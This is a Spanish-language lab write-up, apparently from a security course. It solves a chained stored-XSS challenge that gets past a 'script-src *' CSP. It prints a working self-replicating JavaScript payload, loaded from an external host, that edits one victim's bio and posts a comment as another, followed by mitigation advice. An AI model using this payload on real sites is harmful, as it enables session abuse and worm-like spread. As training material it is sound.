![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Extra-Lab%20Blog%20Hacklab%20v2-orange)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Stored%20XSS%20encadenado%20%2B%20CSP%20bypass-critical)

# 🔗 EXTRA — Laboratorio "Blog Hacklab v2" (Stored XSS encadenado + bypass de `script-src *`)

> ℹ️ **Nota:** Lab **#43** (HackLab 2025). **NO es el Objetivo 4 del curso** (ese es [Blog Hacklab #29](04-lab-blog-hacklab.md)); lo resolví igual como **extra** por ser la versión difícil (solo **~3%** lo resolvió). Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

> Blog con secciones **Comentarios** y **Biografías** (de usuarios "expertos"). Usuario propio: `hacklab` / `hacklab2025`.
> **Objetivo:** lograr que la usuaria **`jeni`** deje un comentario. Pero **jeni NUNCA entra a "comentarios"** (cree que es inseguro); **solo entra a "biografías"**.
> Disparador de ingeniería social: hace que **primero entre Pepe y luego Jeni**.

---

## 🔍 Análisis

- Secciones: `/comments` (comentar), `/biographies` (bios de expertos), `/profile` (editar mi bio + imagen).
- **Comentarios se renderizan como HTML crudo** (inyección confirmada: un `<img>` del comentario queda como elemento real).
- En **/biographies** figuran los expertos: **@pepe** (experto, bio pública "Experto en Ciberseguridad"), @bob, @diego… **`hacklab` NO es experto** (su bio no se muestra; mass-assignment de `expert`/`is_expert`/`role` no funcionó).
- **CSP en TODAS las páginas:** `script-src *`.

### La trampa: `script-src *`

`script-src *` parece permisivo pero **sigue bloqueando scripts inline y event-handlers** (`<script>…</script>`, `onerror=`, `onload=`) — lo confirmé: ni el `<script>` inline ni el `<img onerror>` ejecutan. **Pero PERMITE cargar scripts externos de cualquier host** (`<script src="https://cualquier-host/x.js">`). Esa `*` es justamente la falla: equivale a no restringir los scripts externos.

- El **upload de imagen** de perfil **re-encodea/valida** la imagen ("Error al procesar la imagen", solo PNG/JPG/JPEG) → no sirve para esconder JS same-origin.
- PNG/JPG empiezan con bytes no-ASCII → no sirven como polyglot JS. GIF (ASCII `GIF89a`) está **rechazado**.

➡️ Única vía de ejecución: **`<script src>` externo**. Hosteé el payload en un host propio (vía jsDelivr, que sirve con `Content-Type: application/javascript`).

### La cadena (por eso "primero Pepe, luego Jeni")

`jeni` solo lee **biografías**. El único payload que ella ejecuta tiene que estar en la **bio de un experto**. El único experto "comprometible" es **Pepe**, que **sí lee comentarios**. Entonces:

1. **Etapa 1 (Pepe en /comments):** un comentario con `<script src=payload.js>`. Pepe lo carga → el payload, **con la sesión de Pepe**, edita **la bio de Pepe** poniéndole `<script src=payload.js>`.
2. **Etapa 2 (Jeni en /biographies):** Jeni ve la bio (experta) de Pepe, que ahora tiene el `<script src=payload.js>` → el payload, **con la sesión de Jeni**, **publica un comentario como Jeni**.

---

## 💥 Explotación

**Payload único** (hosteado externamente), con routing por `location.pathname`:

```js
(function () {
  try {
    var p = location.pathname;
    var S = 'https://<host-externo>/bhpayload.js'; // misma URL (self-reference)
    if (p.indexOf('/comment') > -1) {              // Etapa 1: corre como Pepe
      var fd = new FormData();
      fd.append('bio', '<script src="' + S + '"><\/script>');
      fetch('/profile', { method:'POST', credentials:'include', body:fd });
    } else if (p.indexOf('/biograph') > -1) {      // Etapa 2: corre como Jeni
      fetch('/comment', { method:'POST', credentials:'include',
        headers:{'Content-Type':'application/x-www-form-urlencoded'},
        body:'content=' + encodeURIComponent('Dejo mi comentario desde la seccion de biografias.') });
    }
  } catch (e) {}
})();
```

Pasos:
1. Hospedar `bhpayload.js` en un host que `script-src *` permita y que sirva `Content-Type: application/javascript` (usé jsDelivr sobre un repo propio).
2. Publicar un comentario: `<script src="https://<host>/bhpayload.js"></script>`.
3. **Self-test:** al cargar `/comments` como `hacklab`, mi propia bio pasó de `PRE_STAGE1` al `<script src=…>` → confirma que **el script externo ejecuta bajo la CSP** y que la etapa 1 funciona.
4. Disparar la ingeniería social (Pepe → Jeni).

Resultado en `/comments`:

```
Ganaste — a10f74afc9461aa148c893f0efa37095
...
jeni   2026-...   Dejo mi comentario desde la seccion de biografias.
```

---

## ✅ Resultado

| Dato | Valor |
|---|---|
| Vectores | **Stored XSS** en comentario **y** en bio de experto (ambos HTML crudo) |
| Bypass CSP | `script-src *` permite `<script src>` externo (bloquea solo inline) |
| Cadena | comentario → **Pepe** edita su bio → **Jeni** (en biografías) comenta |
| **Flag** | `a10f74afc9461aa148c893f0efa37095` |

Juez: **válido** → laboratorio **Resuelto** (~3% lo resolvió). ✅

---

## 🛡️ Mitigación

- **Codificar la salida** de comentarios **y** de bios (`escape`/`htmlspecialchars`/autoescape de la plantilla) → el `<script>` jamás se vuelve un tag real.
- **CSP correcta:** `script-src 'self'` (o nonces/hashes por request), **NUNCA `*`**. `script-src *` no restringe scripts externos → inútil contra XSS que puede inyectar un `<script src>`.
- **Sanitización con lista blanca** (sin `<script>`, sin atributos `on*`, sin `src/href` peligrosos) para campos que permitan formato.
- Upload de imágenes: validar tipo real + **re-encodear** (ya lo hacen) y servir desde un dominio/sandbox aparte con `Content-Type` fijo y `X-Content-Type-Options: nosniff`.

> **Lección:** `script-src *` es un anti-patrón. Una CSP mal puesta da falsa sensación de seguridad: acá no aportó nada porque el atacante solo necesitaba un `<script src>` externo.
